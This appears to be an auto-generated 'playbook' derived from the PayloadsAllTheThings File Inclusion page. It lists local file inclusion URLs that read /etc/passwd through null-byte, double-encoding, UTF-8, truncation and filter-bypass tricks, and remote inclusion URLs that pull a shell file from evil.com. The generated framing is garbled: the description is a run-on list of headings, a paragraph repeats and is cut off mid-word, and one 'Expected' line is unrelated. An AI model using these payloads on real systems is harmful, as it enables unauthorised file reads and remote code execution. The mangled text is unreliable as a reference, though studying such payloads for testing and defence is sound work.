# File Inclusion

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-199E51160C020D1F`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: File Inclusion/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/File%20Inclusion/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Local File Inclusion Null Byte Double Encoding UTF-8 Encoding Path Truncation Filter Bypass Remote File Inclusion Null Byte Double Encoding Bypass allow_url_include Labs References

## Concept

Tools Local File Inclusion Null Byte Double Encoding UTF-8 Encoding Path Truncation Filter Bypass Remote File Inclusion Null Byte Double Encoding Bypass allow_url_include Labs References

## Objective

Reproduce the documented solution for File Inclusion and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Local File Inclusion
- Local File Inclusion (command 2)
- Null Byte
- Double Encoding

## Tools

python, file

## Phases

### analysis: Local File Inclusion

File Inclusion Vulnerability should be differentiated from Path Traversal. The Path Traversal vulnerability allows an attacker to access a file, usually exploiting a "reading" mechanism implemented in the target application, when the File Inclusion will lead to the execution of arbitrary code. Consider a PHP script that includes a file based on user input. If proper sanitization is not in place, an attacker could manipulate the page parameter to include local or remote files, leading to unauthor

### analysis: Local File Inclusion (command 2)

File Inclusion Vulnerability should be differentiated from Path Traversal. The Path Traversal vulnerability allows an attacker to access a file, usually exploiting a "reading" mechanism implemented in the target application, when the File Inclusion will lead to the execution of arbitrary code. Consider a PHP script that includes a file based on user input. If proper sanitization is not in place, an attacker could manipulate the page parameter to include local or remote files, leading to unauthor

```bash
http://example.com/index.php?page=../../../etc/passwd
```

### analysis: Null Byte

:warning: In versions of PHP below 5.3.4 we can terminate with null byte (%00). Example: Joomla! Component Web TV 1.0 - CVE-2010-1470

```bash
http://example.com/index.php?page=../../../etc/passwd%00
```

**Expected:** {{BaseURL}}/index.php?option=com_webtv&controller=../../../../../../../../../../etc/passwd%00

### analysis: Double Encoding

Perform the documented Double Encoding step.

```bash
http://example.com/index.php?page=%252e%252e%252fetc%252fpasswd
http://example.com/index.php?page=%252e%252e%252fetc%252fpasswd%00
```

### analysis: UTF-8 Encoding

Perform the documented UTF-8 Encoding step.

```bash
http://example.com/index.php?page=%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd
http://example.com/index.php?page=%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd%00
```

### analysis: Path Truncation

On most PHP installations a filename longer than 4096 bytes will be cut off so any excess chars will be thrown away.

```bash
http://example.com/index.php?page=../../../etc/passwd............[ADD MORE]
http://example.com/index.php?page=../../../etc/passwd\.\.\.\.\.\.[ADD MORE]
http://example.com/index.php?page=../../../etc/passwd/./././././.[ADD MORE]
http://example.com/index.php?page=../../../[ADD MORE]../../../../etc/passwd
```

### exploitation: Filter Bypass

Perform the documented Filter Bypass step.

```bash
http://example.com/index.php?page=....//....//etc/passwd
http://example.com/index.php?page=..///////..////..//////etc/passwd
http://example.com/index.php?page=/%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../etc/passwd
```

### analysis: Remote File Inclusion

Remote File Inclusion (RFI) is a type of vulnerability that occurs when an application includes a remote file, usually through user input, without properly validating or sanitizing the input. Remote File Inclusion doesn't work anymore on a default configuration since allow_url_include is now disabled since PHP 5. Most of the filter bypasses from LFI section can be reused for RFI.

Documented artifact:
allow_url_include = On

### analysis: Remote File Inclusion (command 2)

Remote File Inclusion (RFI) is a type of vulnerability that occurs when an application includes a remote file, usually through user input, without properly validating or sanitizing the input. Remote File Inclusion doesn't work anymore on a default configuration since allow_url_include is now disabled since PHP 5. Most of the filter bypasses from LFI section can be reused for RFI.

```bash
http://example.com/index.php?page=http://evil.com/shell.txt
```

### analysis: Null Byte

Perform the documented Null Byte step.

```bash
http://example.com/index.php?page=http://evil.com/shell.txt%00
```

### analysis: Double Encoding

Perform the documented Double Encoding step.

```bash
http://example.com/index.php?page=http:%252f%252fevil.com%252fshell.txt
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `File Inclusion/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/File%20Inclusion/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
